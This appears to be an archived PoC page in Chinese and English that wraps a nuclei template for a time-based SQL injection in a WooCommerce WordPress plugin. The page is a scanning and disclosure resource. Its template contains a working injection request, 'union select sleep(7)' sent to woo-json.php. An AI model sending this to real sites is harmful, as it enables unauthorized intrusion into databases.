---
title: 'wp-smart-manager-sqli: Smart Manager for WooCommerce & WPeC <= 3.9.6 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Smart Manager for WooCommerce & WPeC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-smart-manager-sqli.yaml
biupoc_url: https://poc.biu.life/ti/rpSSK2eHKdyjrIXRjs79q9oRa2ljE3Xv7fkBKhFZGe9urNfOCLZ_O1m0oB-rUajv5opEO27bgrpSwZ2087RyJMybaEbtr7-FsBmVe8QQvkTeKAVXhsXpjvkZvcH1E2jq5ptfiPU
references:
- https://wpscan.com/plugin/smart-manager-for-wp-e-commerce/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-smart-manager-for-woocommerce-wpec-sql-injection-3-9-6
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-smart-manager-for-woocommerce-wpec-sql-injection-3-9-6/
- http://cinu.pl/research/wp-plugins/mail_0666ceeca20683907bf82514e8f93e0f.html
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/smart-manager-for-wp-e-commerce
---

# wp-smart-manager-sqli: Smart Manager for WooCommerce & WPeC <= 3.9.6 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rpSSK2eHKdyjrIXRjs79q9oRa2ljE3Xv7fkBKhFZGe9urNfOCLZ_O1m0oB-rUajv5opEO27bgrpSwZ2087RyJMybaEbtr7-FsBmVe8QQvkTeKAVXhsXpjvkZvcH1E2jq5ptfiPU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Smart Manager for WooCommerce & WPeC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Smart Manager For WooCommerce – Stock Management, Bulk Edit & more… WordPress plugin was affected by an Unauthenticated SQL Injection security vulnerability.

## PoC

```yaml
id: wp-smart-manager-sqli

info:
  name: Smart Manager for WooCommerce & WPeC <= 3.9.6 - SQL Injection
  author: r3Y3r53
  severity: critical
  description: |
    The Smart Manager For WooCommerce – Stock Management, Bulk Edit & more… WordPress plugin was affected by an Unauthenticated SQL Injection security vulnerability.
  remediation: Fixed in version 3.9.7
  reference:
    - https://wpscan.com/vulnerability/e060fbff-792f-4fb5-baa5-82d80240ec99
    - http://cinu.pl/research/wp-plugins/mail_0666ceeca20683907bf82514e8f93e0f.html
    - https://wordpress.org/plugins/smart-manager-for-wp-e-commerce/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    publicwww-query: "/wp-content/plugins/smart-manager-for-wp-e-commerce/"
  tags: time-based-sqli,wpscan,wp,wp-plugin,wordpress,smart-manager-for-wp-e-commerce,sqli,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/smart-manager-for-wp-e-commerce/readme.txt HTTP/1.1
        Host: {{Hostname}}
      - |
        @timeout: 15s
        POST /wp-content/plugins/smart-manager-for-wp-e-commerce/sm/woo-json.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        cmd=saveData&edited=%5B%7B%22id%22%3A%22+1%29+union+select+sleep%287%29%2C2%3B+--+%22%7D%5D

    matchers:
      - type: dsl
        dsl:
          - 'duration_2>=7'
          - 'status_code_2 == 500'
          - 'contains(body_1, "Smart Manager for e-Commerce")'
          - 'contains(body_2, "rel=\"preconnect") || contains(body, "Error</title>")'
        condition: and
# digest: 4b0a00483046022100903458b91755219b9e533778ef196225969b15ff4221276cff01448010ff9b63022100ea948fb0ac39002906cfa6a4f41afb14a178b715cf64ae3bdc344b8d0ed5f060:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-smart-manager-sqli-smart-manager-for-woocommerce-wpec-3-9-6-sql-injection.yaml`](../../pocs/2025/2025_wp-smart-manager-sqli-smart-manager-for-woocommerce-wpec-3-9-6-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-smart-manager-sqli.yaml
- https://wpscan.com/plugin/smart-manager-for-wp-e-commerce/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-smart-manager-for-woocommerce-wpec-sql-injection-3-9-6
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-smart-manager-for-woocommerce-wpec-sql-injection-3-9-6/
- http://cinu.pl/research/wp-plugins/mail_0666ceeca20683907bf82514e8f93e0f.html
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/smart-manager-for-wp-e-commerce
